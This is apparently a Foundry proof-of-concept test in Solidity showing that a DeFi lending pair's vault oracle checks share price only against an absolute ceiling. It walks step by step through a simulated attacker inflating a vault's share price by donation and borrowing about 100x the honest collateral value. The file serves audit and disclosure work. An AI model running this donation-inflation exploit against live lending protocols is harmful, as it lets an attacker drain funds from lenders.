// SPDX-License-Identifier: MIT
pragma solidity 0.8.28;

import { Test } from "forge-std/Test.sol";
import { ResupplyPair } from "src/protocol/ResupplyPair.sol";
import { BasicVaultOracle } from "src/protocol/BasicVaultOracle.sol";
import { IResupplyPairErrors } from "src/protocol/pair/IResupplyPairErrors.sol";

/*
  PROOF: BasicVaultOracle's only sanity check on an ERC4626 collateral vault's
  share price is a single ABSOLUTE ceiling, `require(_price < 1e22)`.
  For a vault whose honest price is 1e18 that ceiling sits 4 orders of magnitude
  above the truth, and ResupplyPairCore derives
      exchangeRate = 1e36 / price
  with no relative-move, TWAP or staleness check. A share price moved to just
  under the ceiling therefore collapses the collateral-per-debt exchange rate by
  ~1e4x, and _isSolvent accepts a position that is ~100x over-borrowed against
  the honest value of its collateral.

  Everything under test is the REAL code: the real BasicVaultOracle and the real
  ResupplyPair (hence the real _updateExchangeRate and _isSolvent). Only the
  surrounding protocol plumbing (core, registry, rate calculator, the collateral
  vault and its underlying) is mocked.
*/

contract MiniERC20 {
    string public name;
    string public symbol;
    uint8 public constant decimals = 18;
    uint256 public totalSupply;
    mapping(address => uint256) public balanceOf;
    mapping(address => mapping(address => uint256)) public allowance;

    constructor(string memory _n, string memory _s) {
        name = _n;
        symbol = _s;
    }

    function mint(address to, uint256 amt) public {
        balanceOf[to] += amt;
        totalSupply += amt;
    }

    function burn(address from, uint256 amt) public {
        balanceOf[from] -= amt;
        totalSupply -= amt;
    }

    function approve(address s, uint256 a) external returns (bool) {
        allowance[msg.sender][s] = a;
        return true;
    }

    function transfer(address to, uint256 a) external returns (bool) {
        balanceOf[msg.sender] -= a;
        balanceOf[to] += a;
        return true;
    }

    function transferFrom(address f, address t, uint256 a) external returns (bool) {
        if (f != msg.sender) {
            uint256 al = allowance[f][msg.sender];
            if (al != type(uint256).max) allowance[f][msg.sender] = al - a;
        }
        balanceOf[f] -= a;
        balanceOf[t] += a;
        return true;
    }
}

/// Minimal ERC4626 whose totalAssets is its underlying balance, so a plain
/// transfer in (a donation) raises the share price. Same shape as the low-supply
/// vault abused in the June 2025 Resupply incident.
contract MockVault is MiniERC20 {
    MiniERC20 public immutable underlying;

    constructor(MiniERC20 _u) MiniERC20("Vault", "vUSD") {
        underlying = _u;
    }

    function asset() external view returns (address) {
        return address(underlying);
    }

    function totalAssets() public view returns (uint256) {
        return underlying.balanceOf(address(this));
    }

    function convertToAssets(uint256 shares) public view returns (uint256) {
        uint256 ts = totalSupply;
        return ts == 0 ? shares : (shares * totalAssets()) / ts;
    }

    function convertToShares(uint256 assets) public view returns (uint256) {
        uint256 ta = totalAssets();
        return ta == 0 ? assets : (assets * totalSupply) / ta;
    }

    function deposit(uint256 assets, address receiver) external returns (uint256 shares) {
        shares = convertToShares(assets);
        underlying.transferFrom(msg.sender, address(this), assets);
        mint(receiver, shares);
    }

    function redeem(uint256 shares, address receiver, address owner) external returns (uint256 assets) {
        assets = convertToAssets(shares);
        burn(owner, shares);
        underlying.transfer(receiver, assets);
    }
}

contract MockCore {
    uint256 public immutable startTime;
    uint256 public constant epochLength = 1 weeks;

    constructor() {
        startTime = (block.timestamp / 1 weeks) * 1 weeks;
    }
}

contract MockRegistry {
    address public token;
    address public rewardHandler;
    address public liquidationHandler;
    address public redemptionHandler;
    address public feeDeposit;

    constructor(address _token) {
        token = _token;
    }

    function claimRewards(address) external {}

    function mint(address to, uint256 amount) external {
        MiniERC20(token).mint(to, amount);
    }
}

contract MockRateCalculator {
    function getNewRate(address, uint256, uint256) external pure returns (uint64, uint128) {
        return (0, 1e18);
    }
}

contract ProofAbsoluteOraclePriceBoundBreaksSolvency is Test {
    uint256 constant MAX_LTV = 85_000; // 85%, 1e5 precision
    uint256 constant BORROW_LIMIT = 10_000_000e18;

    MiniERC20 underlying;
    MiniERC20 stable;
    MiniERC20 gov;
    MockVault vault;
    BasicVaultOracle oracle;
    MockCore core;
    MockRegistry registry;
    ResupplyPair pair;

    address attacker = address(0xA11CE);
    address seeder = address(0x5EED);

    function setUp() public {
        underlying = new MiniERC20("Underlying", "U");
        stable = new MiniERC20("reUSD", "reUSD");
        gov = new MiniERC20("Gov", "GOV");
        vault = new MockVault(underlying);
        oracle = new BasicVaultOracle("BasicVaultOracle");
        core = new MockCore();
        registry = new MockRegistry(address(stable));

        // Seed the vault so the honest share price is exactly 1e18.
        underlying.mint(seeder, 1_000e18);
        vm.startPrank(seeder);
        underlying.approve(address(vault), type(uint256).max);
        vault.deposit(1_000e18, seeder);
        vm.stopPrank();
        assertEq(oracle.getPrices(address(vault)), 1e18, "honest price should be 1e18");

        pair = new ResupplyPair(
            address(core),
            abi.encode(
                address(vault),
                address(oracle),
                address(new MockRateCalculator()),
                MAX_LTV,
                BORROW_LIMIT,
                uint256(5_000), // liquidationFee
                uint256(0), // mintFee
                uint256(0) // protocolRedemptionFee
            ),
            abi.encode(address(registry)),
            abi.encode("proof-pair", address(gov), address(0), uint256(0))
        );
    }

    function testAbsolutePriceBoundPermits1e4xCollateralOvervaluation() public {
        // --- Honest state -------------------------------------------------
        uint256 honestRate = pair.updateExchangeRate();
        assertEq(honestRate, 1e18, "honest exchange rate is 1e36/1e18");

        // Attacker posts 10_000 underlying as collateral -> 10_000e18 shares.
        underlying.mint(attacker, 10_000e18);
        vm.startPrank(attacker);
        underlying.approve(address(pair), type(uint256).max);
        pair.addCollateral(10_000e18, attacker);
        vm.stopPrank();

        uint256 collShares = pair.userCollateralBalance(attacker);
        assertEq(collShares, 10_000e18, "collateral in shares");
        // Honest value of that collateral, in underlying:
        assertEq(vault.convertToAssets(collShares), 10_000e18, "honest collateral value");

        // At the honest price, 85% LTV caps the debt at 8_500e18. A 1_000_000e18
        // borrow is wildly insolvent and the real _isSolvent rejects it.
        vm.prank(attacker);
        vm.expectRevert(
            abi.encodeWithSelector(
                IResupplyPairErrors.Insolvent.selector,
                1_000_000e18,
                10_000e18,
                1e18
            )
        );
        pair.borrow(1_000_000e18, 0, attacker);

        // --- Move the share price to just under the oracle's ceiling -------
        // totalAssets/totalSupply must reach 9_990 for price == 9.99e21 < 1e22.
        uint256 supply = vault.totalSupply(); // 11_000e18
        uint256 donation = supply * 9_989;
        underlying.mint(attacker, donation);
        vm.prank(attacker);
        underlying.transfer(address(vault), donation);

        uint256 inflatedPrice = oracle.getPrices(address(vault)); // does NOT revert
        assertEq(inflatedPrice, 9_990e18, "price moved 9990x and still passes require(_price < 1e22)");
        assertLt(inflatedPrice, 1e22, "the only guard is this absolute ceiling");

        // --- The exchange rate collapses by the same factor ---------------
        uint256 inflatedRate = pair.updateExchangeRate();
        assertEq(inflatedRate, 1e36 / inflatedPrice, "exchangeRate = 1e36/price");
        assertEq(honestRate / inflatedRate, 9_990, "collateral requirement cut 9990x");

        // --- The identical borrow is now accepted as solvent --------------
        vm.prank(attacker);
        pair.borrow(1_000_000e18, 0, attacker);

        assertEq(stable.balanceOf(attacker), 1_000_000e18, "borrowed 1e6 reUSD");

        // The attacker's collateral never changed: still 10_000e18 shares.
        assertEq(pair.userCollateralBalance(attacker), 10_000e18, "same collateral shares");

        // Protocol accounting now believes this position is solvent at 85% LTV,
        // while the shares posted were bought for 10_000e18 of underlying --
        // a 100x over-borrow against the honestly-funded collateral.
        uint256 debt = pair.toBorrowAmount(pair.userBorrowShares(attacker), true, false);
        assertGe(debt, 1_000_000e18, "debt recorded");
        assertEq(debt / 10_000e18, 100, "borrowed 100x the honest collateral value");
    }
}
